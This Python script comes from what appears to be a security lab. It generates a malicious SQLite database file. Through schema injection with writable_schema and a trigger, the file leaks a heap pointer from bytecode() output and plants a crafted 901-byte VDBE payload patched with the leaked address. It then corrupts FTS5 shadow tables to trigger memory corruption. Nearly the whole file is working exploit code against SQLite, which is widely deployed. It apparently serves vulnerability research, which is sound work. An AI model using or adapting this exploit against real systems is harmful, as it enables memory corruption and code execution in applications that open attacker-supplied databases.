# COPY (unmodified) of agents/jop-firstfree/gen_ff.py for agents/xlog-lab.
# (dynamic 901-byte payload montage with a general SQL patch list.)
#!/usr/bin/env python3
"""gen_ff_big.py - COPY (lab only) of agents/sqllog-lab/gen_ff.py with an optional big table n(x,y) (nrows) for the temp-hijack-lab sorter-spill experiment. Original header follows.
"""
"""gen_ff.py - dynamic 901-byte VDBE payload base (same montage as
agents/arb-write/gen_dyn_fce5.py) with a GENERAL patch list: any payload byte
range (4 or 8 bytes) can be computed in SQL from the runtime bytecode() leak.

patches: list of (payload_offset, size, hex_expr)
  hex_expr is a SQL scalar expression (evaluated in the CTE that defines
  ptr(n) = leaked Fts5FullTable* as an integer) returning 2*size uppercase
  hex chars, written into the payload at payload_offset (LE byte order as
  produced by unhex()).

Helpers for expressions:
  dyn_low32_plus(d)  -> hex8 of (low32(leak) + d) & 0xffffffff   (for P3)
  dyn_ptr_le(d)      -> hex16 of leak + d in little-endian byte order (for P4)
  fixed_hex(s)       -> literal hex string from Python bytes
"""
import os, sqlite3
import gen_pw, mkprog, gen_dyn_fce5  # noqa: E402  (gen_pw/mkprog/gen_dyn_fce5 read-only)

PAY_ID = gen_dyn_fce5.PAY_ID


def dyn_low32_plus(d):
    return "printf('%%08X', ((((SELECT n FROM ptr) & 4294967295) + %d) & 4294967295))" % d


def dyn_ptr_le(d):
    h = "printf('%%016X', (SELECT n FROM ptr) + %d)" % d
    rev = "||".join("substr(h,%d,2)" % k for k in (15, 13, 11, 9, 7, 5, 3, 1))
    return "(SELECT %s FROM (SELECT %s AS h))" % (rev, h)


def fixed_hex(b):
    return "'%s'" % bytes(b).hex().upper()


def _block_expr(patches):
    """build unhex(...) expression replacing the patched ranges of `block`."""
    parts = []
    prev = 0            # block offset
    for (poff, size, expr) in sorted(patches):
        b = 4 + poff    # block = 4-byte BE size prefix + payload
        assert b >= prev, (poff, prev)
        if b > prev:
            parts.append("hex(substr(block,%d,%d))" % (prev + 1, b - prev))
        parts.append("(%s)" % expr)
        prev = b + size
    parts.append("hex(substr(block,%d))" % (prev + 1))
    return "unhex(" + " || ".join(parts) + ")"


def build(src, out, patches, nrow=2, pagesize=1024, nrows=None, ntext=None):
    if os.path.exists(out):
        os.remove(out)
    con = sqlite3.connect(out)
    con.execute("PRAGMA page_size=%d" % pagesize)
    con.execute("ATTACH '%s' AS s" % src)
    for (name, cols, suffix) in [
        ("p_tx_data", "id INTEGER PRIMARY KEY, block BLOB", ""),
        ("p_tx_idx", "segid, term, pgno, PRIMARY KEY(segid, term)", " WITHOUT ROWID"),
        ("p_tx_docsize", "id INTEGER PRIMARY KEY, sz BLOB", ""),
        ("p_tx_config", "k PRIMARY KEY, v", " WITHOUT ROWID"),
        ("p_tx_content", "id INTEGER PRIMARY KEY, c0, c1", ""),
        ("p_ty_data", "id INTEGER PRIMARY KEY, block BLOB", ""),
        ("p_ty_idx", "segid, term, pgno, PRIMARY KEY(segid, term)", " WITHOUT ROWID"),
        ("p_ty_docsize", "id INTEGER PRIMARY KEY, sz BLOB", ""),
        ("p_ty_config", "k PRIMARY KEY, v", " WITHOUT ROWID"),
    ]:
        tbl = name[2:]
        con.execute("CREATE TABLE %s(%s)%s" % (name, cols, suffix))
        con.execute("INSERT INTO %s SELECT * FROM s.%s" % (name, tbl))
    con.commit()
    con.execute("DETACH s")
    con.execute("CREATE VIRTUAL TABLE ft USING fts5(a)")
    con.execute("INSERT INTO ft(a) VALUES('hello world')")
    con.execute("CREATE TABLE n(x)")
    con.executemany("INSERT INTO n VALUES(?)", [(i,) for i in range(nrow)])
    if nrows is not None:
        for tn in ("b", "c"):
            con.execute("CREATE TABLE %s(x, y)" % tn)
            con.executemany("INSERT INTO %s VALUES(?,?)" % tn, nrows)
    con.execute("CREATE TABLE go(x)")
    con.execute("INSERT INTO go VALUES(1)")
    for v in ["CREATE VIEW pwn AS SELECT 'decoy' AS z WHERE 0",
              "CREATE VIEW lp AS SELECT 'decoy' AS v WHERE 0",
              "CREATE VIEW ptxdyn AS SELECT 1 AS id, zeroblob(0) AS block WHERE 0",
              "CREATE VIEW tx_data AS SELECT 1 AS id, zeroblob(0) AS block WHERE 0",
              "CREATE VIEW tx_idx AS SELECT 1 AS segid, 2 AS term, 3 AS pgno WHERE 0",
              "CREATE VIEW tx_docsize AS SELECT 1 AS id, zeroblob(0) AS sz WHERE 0",
              "CREATE VIEW tx_config AS SELECT 1 AS k, 2 AS v WHERE 0",
              "CREATE VIEW tx_content AS SELECT 1 AS id, 2 AS c0, 3 AS c1 WHERE 0",
              "CREATE VIEW ty_data AS SELECT 1 AS id, zeroblob(0) AS block WHERE 0",
              "CREATE VIEW ty_idx AS SELECT 1 AS segid, 2 AS term, 3 AS pgno WHERE 0",
              "CREATE VIEW ty_docsize AS SELECT 1 AS id, zeroblob(0) AS sz WHERE 0",
              "CREATE VIEW ty_config AS SELECT 1 AS k, 2 AS v WHERE 0"]:
        con.execute(v)
    con.commit()
    con.close()

    lp_sql = ("CREATE TABLE IF NOT EXISTS lp AS SELECT p4 AS v FROM "
              "bytecode('SELECT rowid FROM ft') WHERE opcode='VOpen'")
    blk = _block_expr(patches)
    ptxdyn_sql = (
        "CREATE TABLE IF NOT EXISTS ptxdyn AS WITH RECURSIVE "
        "leak(v) AS (SELECT p4 FROM bytecode('SELECT rowid FROM ft') WHERE opcode='VOpen'), "
        "hexs(s) AS (SELECT upper(substr(v,6)) FROM leak WHERE v LIKE 'vtab:%%'), "
        "c(i,n) AS (SELECT 1,0 UNION ALL SELECT i+1, n*16 + instr('0123456789ABCDEF', substr(hexs.s,i,1)) - 1 FROM c, hexs WHERE i <= length(hexs.s)), "
        "ptr(n) AS (SELECT n FROM c ORDER BY i DESC LIMIT 1) "
        "SELECT id, CASE WHEN id=%d THEN %s ELSE block END AS block FROM p_tx_data"
        % (PAY_ID, blk))
    trig = ("CREATE TRIGGER tr AFTER INSERT ON go BEGIN "
            "INSERT INTO pwn SELECT 'leak:'||v FROM lp; "
            "DELETE FROM tx_data; INSERT INTO tx_data SELECT * FROM ptxdyn; "
            "DELETE FROM tx_idx; INSERT INTO tx_idx SELECT * FROM p_tx_idx; "
            "DELETE FROM tx_docsize; INSERT INTO tx_docsize SELECT * FROM p_tx_docsize; "
            "DELETE FROM tx_config; INSERT INTO tx_config SELECT * FROM p_tx_config; "
            "DELETE FROM tx_content; INSERT INTO tx_content SELECT * FROM p_tx_content; "
            "DELETE FROM ty_data; INSERT INTO ty_data SELECT * FROM p_ty_data; "
            "DELETE FROM ty_idx; INSERT INTO ty_idx SELECT * FROM p_ty_idx; "
            "DELETE FROM ty_docsize; INSERT INTO ty_docsize SELECT * FROM p_ty_docsize; "
            "DELETE FROM ty_config; INSERT INTO ty_config SELECT * FROM p_ty_config; "
            "INSERT INTO pwn SELECT count(*) FROM n CROSS JOIN ty('a*') AS y CROSS JOIN tx('c0 : a') AS x; "
            "END")
    con = sqlite3.connect(out)
    con.execute("PRAGMA writable_schema=ON")
    rows = [
        ('table', 'lp', 'lp', 3, lp_sql),
        ('table', 'ptxdyn', 'ptxdyn', 3, ptxdyn_sql),
        ('table', 'pwn', 'pwn', 3, 'CREATE TABLE IF NOT EXISTS pwn(z)'),
        ('index', 'txcreate', 'tx', 0, 'CREATE VIRTUAL TABLE tx USING fts5(c0, c1)'),
        ('index', 'tycreate', 'ty', 0, "CREATE VIRTUAL TABLE ty USING fts5(c0, content='')"),
        ('index', 'tr', 'go', 0, trig),
    ]
    for (typ, name, tbl, root, sql) in rows:
        con.execute("INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES(?,?,?,?,?)",
                    (typ, name, tbl, root, sql))
    con.commit()
    con.execute("PRAGMA writable_schema=RESET")
    con.commit()
    con.close()
    print("built %s (LEAK patch ranges: %s)" % (out, [(p[0], p[1]) for p in patches]))
